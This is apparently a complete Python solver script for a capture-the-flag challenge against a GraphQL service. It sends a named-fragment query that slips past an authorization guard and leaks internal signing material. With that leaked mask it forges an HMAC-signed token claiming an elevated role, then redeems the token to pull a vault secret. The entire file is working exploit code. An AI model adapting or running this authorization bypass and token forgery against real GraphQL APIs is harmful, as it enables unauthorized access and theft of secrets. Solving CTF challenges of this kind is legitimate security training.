#!/usr/bin/env python3
# Alchemist GraphQL Core v4.2 solver: fragment policy bypass -> leak d_hint_mask -> HMAC token forge.
import base64, hmac, hashlib, json, urllib.request, ssl, sys

B = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "https://c5pdzvjbthccf2po.t.ctf.tg"
REDUCED_PRIME = 65521
ctx = ssl.create_default_context()

def gql(query):
    req = urllib.request.Request(B + "/graphql", data=json.dumps({"query": query}).encode(),
                                 headers={"Content-Type": "application/json"}, method="POST")
    return json.loads(urllib.request.urlopen(req, timeout=15, context=ctx).read().decode())

def b64u(b): return base64.urlsafe_b64encode(b).decode().rstrip("=")

# 1) leak internal config past the guard via a named fragment
cfg = gql("query { ...F } fragment F on Query { internalSigningConfig }")["data"]["internalSigningConfig"]
kid, d_hint_mask = cfg["kid"], cfg["d_hint_mask"]
print("[+] leaked d_hint_mask:", d_hint_mask)

# 2) forge token (epk.x controls twist_seed; signature is HMAC all the way down)
epk_x = 1
twist_seed = epk_x % REDUCED_PRIME
header = {"alg": "ES256-CUSTOM", "crit": ["epk_twist"], "kid": kid, "epk": {"x": hex(epk_x)}}
payload = {"role": "ROLE_ALCHEMIST"}
h = b64u(json.dumps(header, separators=(",", ":")).encode())
p = b64u(json.dumps(payload, separators=(",", ":")).encode())
derived = hmac.new(bytes.fromhex(d_hint_mask), f"{twist_seed}:{kid}".encode(), hashlib.sha256).digest()
sig = b64u(hmac.new(derived, f"{h}.{p}".encode(), hashlib.sha256).digest())
token = f"{h}.{p}.{sig}"

# 3) redeem
res = gql('{ vaultSecret(token: "%s") }' % token)
print("[+]", json.dumps(res["data"]["vaultSecret"]))
